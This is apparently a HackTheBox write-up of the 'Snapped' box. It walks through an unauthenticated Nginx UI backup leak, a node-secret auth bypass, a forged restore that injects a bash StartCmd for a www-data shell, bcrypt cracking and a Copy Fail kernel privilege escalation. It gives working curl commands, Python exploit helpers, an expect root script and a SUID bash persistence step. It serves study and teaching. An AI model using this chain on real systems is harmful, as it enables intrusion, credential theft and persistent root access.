---
tags:
  - CTF
  - HackTheBox
  - writeup
  - nginx-ui
  - unauth-backup-disclosure
  - aes-cbc
  - node-secret-auth-bypass
  - encrypted-restore-rce
  - terminal-startcmd-injection
  - bcrypt-cracking
  - cve-2026-31431
  - copy-fail
  - af-alg
  - splice
  - page-cache-write
  - linux-privesc
  - kernel-lpe
difficulty: Hard
platform: HackTheBox
date: 2026-05-21
status: Pwned ✅
flags:
  user: c58effea399c3d75ba3b4127a7dba7f2
  root: ebf471459564b364d0a52b9e8db66cd8
---

# Snapped — HackTheBox

**Start:** 2026-05-21 22:12 MDT | **End:** 2026-05-21 23:16 MDT | **Elapsed:** ~1h 04m

---

## Summary

Snapped is a Hard Linux box running an `Nginx UI` v2.3.2 admin panel on a vhost. Initial recon revealed an unauthenticated backup endpoint (`GET /api/backup`) that returns an AES-CBC encrypted archive together with the key and IV in the `X-Backup-Security` response header. Decrypting the backup leaks `app.ini` (containing `NodeSettings.Secret`) and the SQLite users database. The leaked `NodeSecret` bypasses all authentication via the `X-Node-Secret` header, enabling a malicious encrypted backup to be `POST`ed to `/api/restore` with a modified `[terminal] StartCmd = /bin/bash` — the service gracefully restarts and `/api/pty` then opens a root-shell-less bash terminal as `www-data`. The SQLite users table yields `jonathan`'s bcrypt hash, cracked to `linkinpark` with rockyou for SSH access and `user.txt`. Privilege escalation uses CVE-2026-31431 ("Copy Fail") — a 732-byte Linux LPE in `authencesn` chained through `AF_ALG` + `splice()` that performs a non-destructive 4-byte page-cache write into `/usr/bin/su`, dropping a root shell on the next `su` invocation.

---

## Flags

| Flag | Value |
|---|---|
| User flag | `c58effea399c3d75ba3b4127a7dba7f2` |
| Root flag | `ebf471459564b364d0a52b9e8db66cd8` |

---

## Enumeration

### /etc/hosts
```
<TARGET_IP> snapped.htb admin.snapped.htb
```

### Nmap
```bash
nmap -sS -p- --min-rate=2000 -T4 -oN nmap-full.txt <TARGET_IP>
nmap -sV -sC -p 22,80 -oN nmap-services.txt <TARGET_IP>
# Open: 22/tcp OpenSSH 9.6p1 Ubuntu 3ubuntu13.15
#       80/tcp nginx 1.24.0 (Ubuntu) → redirects to http://snapped.htb/
```

### Vhost discovery
```bash
ffuf -u http://snapped.htb -H "Host: FUZZ.snapped.htb" \
  -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-20000.txt \
  -mc 200,301,302,403,401 -fs 154 -t 50 -s
# admin.snapped.htb → Nginx UI SPA (title "Nginx UI")
```

### Fingerprinting Nginx UI
```bash
# JS bundle reveals routes /install /login /nodes /users plus encrypted POST /login flow
curl -s http://admin.snapped.htb/assets/index-DoHxQupa.js | grep -oE '"/[a-z_/-]*"' | sort -u

# /api/install returns lock:true,timeout:false → install completed, login required
curl -s http://admin.snapped.htb/api/install
# {"lock":true,"timeout":false}

# /api/oidc_uri = 404 but /api/casdoor_uri = 200 → version < 2.3.3 (OIDC route added in 2.3.3)
```

> [!note]
> **Map Frontend Bundles To Backend Versions**
> Single-page-app bundles often disclose route names and chunk filenames that uniquely identify the backend version. Diff route presence/absence (`/api/oidc_uri` vs `/api/casdoor_uri`) against upstream tags on GitHub to narrow the version window before searching for CVEs.

### Directory brute on the admin vhost
```bash
feroxbuster -u http://admin.snapped.htb/ \
  -w /usr/share/seclists/Discovery/Web-Content/raft-medium-words.txt \
  -k -q -t 50 --filter-status 404 -d 1
# 403 /mcp ← auth-gated
# 200 /assets/* SPA bundles
```

---

## Step 1 — Unauthenticated Backup Disclosure In Nginx UI ≤ 2.3.2

The Nginx UI `router/routers.go` registers `backup.InitRouter(root)` directly on the `/api` group, *outside* the `middleware.AuthRequired()` group. This exposes two endpoints with no authentication:

```go
// api/backup/router.go (v2.3.2)
r.GET("/backup", CreateBackup)
r.POST("/restore", middleware.EncryptedForm(), RestoreBackup)
```

`CreateBackup` returns an AES-256-CBC encrypted zip *and* hands the key+IV back in the `X-Backup-Security` response header:

```bash
# Pull the backup and capture headers
curl -s -D headers.txt -o backup.zip http://admin.snapped.htb/api/backup
grep -i 'X-Backup-Security' headers.txt
# X-Backup-Security: <KEY_B64>:<IV_B64>
```

Outer archive layout:
```
hash_info.txt   (AES-encrypted)
nginx-ui.zip    (AES-encrypted) — contains app.ini + database.db
nginx.zip       (AES-encrypted) — contains /etc/nginx tree
```

Decrypt with the disclosed key/IV:

```python
# decrypt.py
import base64
from Crypto.Cipher import AES
from Crypto.Util.Padding import unpad

key = base64.b64decode("<KEY_B64>")
iv  = base64.b64decode("<IV_B64>")
for f in ("nginx-ui.zip","nginx.zip","hash_info.txt"):
    enc = open(f,"rb").read()
    dec = unpad(AES.new(key, AES.MODE_CBC, iv).decrypt(enc), 16)
    open(f+".dec","wb").write(dec)
```

```bash
unzip nginx-ui.zip.dec -d nginx-ui/   # app.ini + database.db
cat nginx-ui/app.ini
# [app]      JwtSecret = 6c4af436-035a-4942-9ca6-172b36696ce9
# [node]     Secret    = c64d7ca1-19cb-4ebe-96d4-49037e7df78e
# [crypto]   Secret    = 5c942292647d73f597f47c0be2237bf7347cdb70a0e8e8558e448318862357d6
# [cert]     Email     = admin@test.htb
```

> [!warning]
> **Audit "Public" Router Groups In Go Web Apps**
> Look for endpoints registered *outside* the auth middleware closure. In `gin`, `r.Group("/", middleware.AuthRequired())` only protects routes inside that group's block. A single misplaced `module.InitRouter(root)` line above the protected group exposes the whole subtree.

---

## Step 2 — Authentication Bypass Via Leaked `X-Node-Secret`

`internal/middleware/middleware.go` short-circuits authentication when the request carries a header matching `settings.NodeSettings.Secret`:

```go
if nodeSecret := getNodeSecret(c); nodeSecret != "" && nodeSecret == settings.NodeSettings.Secret {
    initUser := user.GetInitUser(c)
    c.Set("Secret", nodeSecret)
    c.Set("user", initUser)
    c.Next()
    return
}
```

Use the value extracted from `app.ini`:

```bash
NS="c64d7ca1-19cb-4ebe-96d4-49037e7df78e"

curl -s -H "X-Node-Secret: $NS" http://admin.snapped.htb/api/user
# {"id":1,"name":"admin",...}

curl -s -H "X-Node-Secret: $NS" http://admin.snapped.htb/api/users
# admin (id=1), jonathan (id=2)
```

> [!tip]
> **Cluster Secrets Are Auth Equivalents**
> Inter-node "shared secret" mechanisms are commonly implemented as an unconditional auth bypass when matched — treat any leaked node/cluster secret as full-admin credentials.

---

## Step 3 — RCE As www-data Via Malicious Restore (`StartCmd` Injection)

`RestoreBackup` writes `app.ini` into the running config dir then gracefully restarts the daemon. `app.ini`'s `[terminal] StartCmd` is the command spawned by the websocket pty endpoint:

```go
// internal/pty/pipeline.go
c := exec.Command(settings.TerminalSettings.StartCmd)
ptmx, err := pty.StartWithSize(c, &pty.Winsize{Cols: 90, Rows: 60})
```

The default `StartCmd = login` fails because nginx-ui runs as `www-data` (no root → `login` aborts). Replace with `/bin/bash`, repack, AES-encrypt with our own key/IV, and `POST /api/restore`:

```python
# build_evil_backup.py
import os, hashlib, base64, zipfile
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad

key, iv = os.urandom(32), os.urandom(16)
enc = lambda b: AES.new(key, AES.MODE_CBC, iv).encrypt(pad(b, 16))

# 1. modified app.ini with StartCmd = /bin/bash
# 2. dummy database.db copied from original
# 3. zip inner archives, then AES encrypt them
# 4. wrap encrypted blobs in outer zip with encrypted hash_info.txt

token = base64.b64encode(key).decode() + ":" + base64.b64encode(iv).decode()
print("SECURITY_TOKEN=", token)
```

Trigger:

```bash
curl -s -X POST http://admin.snapped.htb/api/restore \
  -H "X-Node-Secret: $NS" \
  -F "backup_file=@restore_backup.zip" \
  -F "security_token=$TOKEN" \
  -F "restore_nginx=false" \
  -F "restore_nginx_ui=true" \
  -F "verify_hash=false"
# {"nginx_ui_restored":true,...}
```

After the 2s graceful restart, connect to the pty websocket with the same NodeSecret:

```python
# pty_shell.py
import websocket, json, time
ws = websocket.create_connection(
    "ws://admin.snapped.htb/api/pty",
    header=["X-Node-Secret: c64d7ca1-19cb-4ebe-96d4-49037e7df78e"])
# MsgType: 0=Init, 1=Data, 2=Resize, 3=Ping
ws.send(json.dumps({"Type": 1, "Data": "id\n"}))
# uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

> [!important]
> **Encrypted Endpoints Aren't Authenticated Endpoints**
> Encryption on the restore body only protects confidentiality of the payload in transit. The endpoint itself was still unauthenticated. Always separate the questions "is this endpoint authenticated?" and "is this payload encrypted?".

---

## Step 4 — Cracking Jonathan's bcrypt → SSH → user.txt

```bash
sqlite3 nginx-ui/database.db "SELECT id, name, password FROM users;"
# 1|admin|$2a$10$8YdBq4e.WeQn8gv9E0ehh.quy8D/4mXHHY4ALLMAzgFPTrIVltEvm
# 2|jonathan|$2a$10$8M7JZSRLKdtJpx9YRUNTmODN.pKoBsoGCBi5Z8/WVGO2od9oCSyWq

echo '$2a$10$8M7JZSRLKdtJpx9YRUNTmODN.pKoBsoGCBi5Z8/WVGO2od9oCSyWq' > jonathan.hash
/usr/sbin/john --wordlist=/usr/share/wordlists/rockyou.txt --format=bcrypt jonathan.hash
# linkinpark        (?)
```

```bash
sshpass -p 'linkinpark' ssh -o StrictHostKeyChecking=no jonathan@<TARGET_IP>
# id; cat /home/jonathan/user.txt
# uid=1000(jonathan) gid=1000(jonathan) groups=1000(jonathan)
# c58effea399c3d75ba3b4127a7dba7f2
```

Admin's hash did not crack under rockyou. Jonathan reuses `linkinpark` for SSH login; password is not accepted for `su root`.

---

## Step 5 — CVE-2026-31431 ("Copy Fail") Kernel LPE → root.txt

`sudo -l` denied. Sudo was at `1.9.15p5-3ubuntu5.24.04.2`, already patched against CVE-2025-32463 (chroot NSS abuse). LinPEAS flagged kernel `6.17.0-19-generic` as **VULNERABLE** to **CVE-2026-31431 (Copy Fail)** — a non-destructive `AF_ALG`/`splice` page-cache write LPE in `authencesn(hmac(sha256),cbc(aes))`.

```bash
# Pull the public 732-byte PoC and ship it
curl -sL https://raw.githubusercontent.com/theori-io/copy-fail-CVE-2026-31431/main/copy_fail_exp.py \
  -o copy_fail_exp.py
sshpass -p 'linkinpark' scp copy_fail_exp.py jonathan@<TARGET_IP>:/tmp/exp.py
```

PoC mechanics (paraphrased):
- Binds an `AF_ALG` socket to `authencesn(hmac(sha256),cbc(aes))`.
- Opens `/usr/bin/su` read-only.
- Pipes a 4-byte payload chunk through `splice()` into the kernel's page cache for the `su` inode at controlled offsets, looping over a zlib-compressed shellcode buffer.
- Calls `system("su")`. The SUID `su` binary now executes from the patched page cache and drops a root shell.

Trigger interactively (the trailing `system("su")` needs a tty):

```bash
# expect wrapper to spawn the SSH session, run the PoC, then grab the flag
expect <<'EOF'
spawn sshpass -p "linkinpark" ssh jonathan@<TARGET_IP>
expect "$ "
send "python3 /tmp/exp.py\n"
expect "#"
send "id\n"
expect "#"
send "cat /root/root.txt\n"
expect "#"
send "cp /bin/bash /tmp/rootbash && chmod 4755 /tmp/rootbash\n"
expect eof
EOF
# uid=0(root) gid=1000(jonathan) groups=1000(jonathan)
# ebf471459564b364d0a52b9e8db66cd8
# /tmp/rootbash now SUID root for re-entry
```

> [!tip]
> **Page-Cache Writes Survive Until Inode Eviction**
> The Copy Fail primitive doesn't modify the on-disk binary — only the kernel's cached pages. The patched `su` works until the page is evicted (e.g., memory pressure). Drop a SUID copy of bash immediately after gaining root so you have stable re-entry that doesn't require re-running the exploit.

> [!warning]
> **Sudo Version Strings Lie**
> `sudo --version` reports `1.9.15p5` which looks vulnerable to CVE-2025-32463, but Ubuntu's `1.9.15p5-3ubuntu5.24.04.2` backport carries the patch. Always check the full `dpkg -l sudo` version string, not just the upstream tag.

---

## Attack Chain Summary

```
nmap → port 80 only → vhost ffuf → admin.snapped.htb (Nginx UI 2.3.2)
  ↓
JS bundle disclosure → identify version window (≤ 2.3.2, no /api/oidc_uri)
  ↓
Unauth GET /api/backup → AES-CBC zip + key/IV in X-Backup-Security header
  ↓
Decrypt → app.ini leaks NodeSettings.Secret + bcrypt hashes
  ↓
X-Node-Secret bypass → full Nginx UI admin
  ↓
Craft malicious encrypted backup (app.ini StartCmd=/bin/bash)
  → POST /api/restore → graceful restart
  ↓
ws://admin.snapped.htb/api/pty + X-Node-Secret → shell as www-data
  ↓
john -m bcrypt rockyou → jonathan : linkinpark → SSH → user.txt
  ↓
CVE-2026-31431 (Copy Fail) AF_ALG/splice page-cache write into /usr/bin/su
  → su drops root shell → root.txt + SUID /tmp/rootbash for persistence
```

---

## Key Concepts

**Public Router Misplacement In Gin**  
Go web apps using `gin-gonic` rely on middleware being attached to a `RouterGroup` rather than to individual routes. Any route registered on the parent group (e.g., the top-level `/api` group) before the authenticated subgroup is silently public. The Nginx UI bug is a classic instance: `backup.InitRouter(root)` was placed adjacent to `public.InitRouter(root)` and `crypto.InitPublicRouter(root)`, but it exposes destructive operations (full config read + restore). When auditing Go HTTP services, walk the entire router tree top-to-bottom and explicitly verify every endpoint lives under an `AuthRequired` closure.

**Encryption ≠ Authentication**  
A backup that ships its decryption key in the response header provides zero access control — encryption alone does not authenticate the requester. The same antipattern shows up in the `/api/restore` flow: the body is AES-encrypted via `EncryptedForm()` middleware, but the endpoint accepts attacker-chosen keys, so encryption only defends against a passive on-path observer. Both confidentiality and authentication need separate primitives.

**Cluster / Node Shared Secrets As Master Keys**  
Many distributed apps include a "node secret" used for inter-node trust. When the middleware short-circuits the entire auth pipeline on a header match, the secret is functionally root-equivalent. Treat any leaked cluster/node/agent secret as an admin credential and search for the matching header name (`X-Node-Secret`, `X-Cluster-Token`, `Agent-Key`, etc.) in the codebase.

**Configuration-Driven Command Execution**  
When an application reads a command string from a config file and spawns it (`TerminalSettings.StartCmd`, `ReloadCmd`, hooks, init scripts), any write-primitive to that config file is an RCE primitive. The restore endpoint here gives us controlled overwrite of `app.ini`; the daemon helpfully restarts to apply our changes. Look for `exec.Command(settings.X)` patterns whenever you have config write access.

**Page-Cache Write Primitives (Copy Fail / Dirty COW Lineage)**  
CVE-2026-31431 is the latest in the "write to the page cache of a privileged file" family that started with Dirty COW (CVE-2016-5195) and continued with Dirty Pipe (CVE-2022-0847). The novel chain here is `AF_ALG` AEAD socket + `splice()` to deliver attacker bytes into the page cache of a file the attacker can only read. Because the on-disk file is untouched, `sha256sum`, AIDE, Tripwire, and similar integrity tools see nothing wrong — but the next process to map that page from cache executes the attacker's bytes. The mitigation is the kernel patch; defense in depth is `mlock`/`MAP_POPULATE` of critical SUID binaries plus per-namespace AppArmor profiles on `AF_ALG`.

---

## Tools

| Tool | Purpose |
|---|---|
| `nmap` | Port + service enumeration |
| `ffuf` | Vhost / subdomain brute force |
| `feroxbuster` | Directory brute force on admin vhost |
| `curl` | Manual API interaction, header inspection |
| `unzip` | Outer backup archive extraction |
| `python3 + pycryptodome` | AES-CBC decrypt + custom backup builder |
| `sqlite3` | Dump `users` table from leaked `database.db` |
| `john` (`--format=bcrypt`) | Crack jonathan's `$2a$10$...` hash |
| `websocket-client` (`pip install websocket-client`) | Drive `/api/pty` websocket as www-data |
| `sshpass` / `ssh` / `scp` | Remote login + file transfer as jonathan |
| `linpeas.sh` | Identify CVE-2026-31431 vulnerability |
| `expect` | Drive interactive PoC + capture `root.txt` |
| `gcc` | Compile NSS module for CVE-2025-32463 attempt (dead end) |

---

## Lessons Learned

1. **Always sweep router groups before deep-diving auth flows.** Five minutes diffing `router/routers.go` against the auth middleware boundary would have surfaced `/api/backup` immediately. When an app has a "complicated" auth flow (encrypted payloads, JWT, 2FA, passkeys), look first for the endpoint that doesn't participate in any of it.

2. **Backup endpoints are crown-jewel targets.** Anything labeled `backup`, `export`, `dump`, `state`, or `snapshot` in a web app is usually the entire database plus secrets in one HTTP call. Try them unauthenticated first, then with any token you have, before reading code.

3. **Map binary versions before searching CVEs.** SPA bundles, error messages, and even chunk filenames pin down build versions. Knowing this was Nginx UI ≤ 2.3.2 specifically (not the newest 2.3.11) let me find the unauth-backup vector that was fixed in 2.3.5+.

4. **Trust LinPEAS's kernel CVE registry, but verify with a working PoC.** `LIKELY VULNERABLE` is a starting point, not a conclusion. CVE-2026-31431 had a 10-line public PoC; CVE-2026-43284 and CVE-2026-43500 also flagged but had no off-the-shelf exploit, so they were lower priority.

5. **Drop persistence immediately after a kernel-cache LPE.** Page-cache primitives are inherently fragile. `cp /bin/bash /tmp/rootbash && chmod 4755 /tmp/rootbash` from inside the root shell takes one second and saves a re-run of the whole exploit chain if the shell drops or the pages get evicted.

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning / service enumeration |
| `ffuf` | Vhost discovery |
| `feroxbuster` | Path discovery on `admin.snapped.htb` |
| `curl` | API interaction, header capture |
| `unzip` | Outer archive extraction |
| `python3` + `pycryptodome` | AES-CBC encrypt/decrypt of inner archives |
| `sqlite3` | Read `database.db` from leaked backup |
| `john` | Crack bcrypt with rockyou |
| `websocket-client` | Communicate with `/api/pty` |
| `sshpass`, `ssh`, `scp` | Remote shell + file transfer |
| `linpeas.sh` | Privesc enumeration, kernel CVE registry |
| `gcc` | Build local exploits / NSS modules |
| `expect` | Drive interactive `su`-based PoC |

---

*HackTheBox — Snapped | Pwned*
